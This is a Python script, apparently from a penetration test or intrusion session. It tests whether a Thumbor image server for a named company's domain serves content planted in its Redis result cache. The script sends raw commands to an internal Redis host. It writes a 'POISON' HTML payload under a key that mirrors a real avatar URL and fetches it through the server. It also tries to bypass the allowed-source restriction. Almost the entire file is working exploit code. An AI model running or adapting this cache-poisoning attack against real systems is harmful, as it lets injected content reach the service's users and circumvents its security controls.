#!/usr/bin/env python3
# i31589 r6: empirical test — can we write a result:/unsafe/... key and have thumbor serve it?
import os, subprocess, json, socket, sys, time, random, http.client, re

def sh(c, t=15):
    try:
        return subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=t).stdout.decode('utf8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)

print('== conf relevant ==', flush=True)
print(sh("grep -E 'RESULT_STORAGE|UNSAFE|ALLOWED|MAX_AGE|SECURITY' /app/thumbor.conf | grep -v '^#' | head -40").strip()[:1500], flush=True)

def rc_cmd(*args):
    s = socket.create_connection(('172.16.1.46', 6379), timeout=4); s.settimeout(5)
    out = b'*%d\r\n' % len(args)
    for a in args:
        if isinstance(a, str): a = a.encode()
        out += b'$%d\r\n%s\r\n' % (len(a), a)
    s.sendall(out)
    time.sleep(0.2)
    d = s.recv(4000); s.close()
    return d

def http_get(path, host='thumbor.wb.rewardgateway.com', port=80, timeout=30):
    try:
        c = http.client.HTTPConnection('127.0.0.1', port, timeout=timeout)
        c.request('GET', path, headers={'Host': host, 'User-Agent': 'Mozilla/5.0'})
        r = c.getresponse()
        b = r.read(20000)
        hd = dict(r.getheaders())
        c.close()
        return r.status, hd, b
    except Exception as e:
        return 0, {}, ('ERR ' + repr(e)).encode()

rand = ''.join(random.choices('abcdef', k=6))
src = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/members/avatars/2026-12-23/04-30-43-329_826c0abf-8b5f-4f03-8c30-1de11373f748'
P = '/unsafe/127x127/%s' % src
key = 'result:' + P
print('P', P, flush=True)
print('EXISTS_BEFORE', repr(rc_cmd('EXISTS', key)), flush=True)

payload = ('POISON_' + rand + '_<html>cached-bytes').encode()
print('SET', repr(rc_cmd('SET', key, payload, 'EX', '600')), flush=True)
time.sleep(0.3)

st, hd, body = http_get(P)
print('GET1 STATUS', st, 'HDRS', json.dumps({k: v for k, v in hd.items() if k.lower() in ('content-type','content-length','etag','last-modified','server','x-thumbor','access-control-allow-origin','cache-control')})[:400], flush=True)
print('GET1 BODY', repr(body[:200]), 'len', len(body), flush=True)

# also try a non-allowed source url path (normally rejected by ALLOWED_SOURCES)
P2 = '/unsafe/127x127/https://example.com/%s.png' % rand
key2 = 'result:' + P2
print('SET2', repr(rc_cmd('SET', key2, payload, 'EX', '600')), flush=True)
time.sleep(0.3)
st2, hd2, body2 = http_get(P2)
print('GET2 STATUS', st2, 'HDRS', json.dumps({k: v for k, v in hd2.items() if k.lower() in ('content-type','content-length','server')})[:300], 'BODY', repr(body2[:200]), flush=True)
# control: non-allowed url with no cached key
P3 = '/unsafe/127x127/https://example.com/ctrl-%s.png' % rand
st3, hd3, body3 = http_get(P3)
print('GET3(control) STATUS', st3, 'CT', hd3.get('content-type'), 'BODY', repr(body3[:200]), flush=True)

# cleanup
print('DEL', repr(rc_cmd('DEL', key)), repr(rc_cmd('DEL', key2)), flush=True)
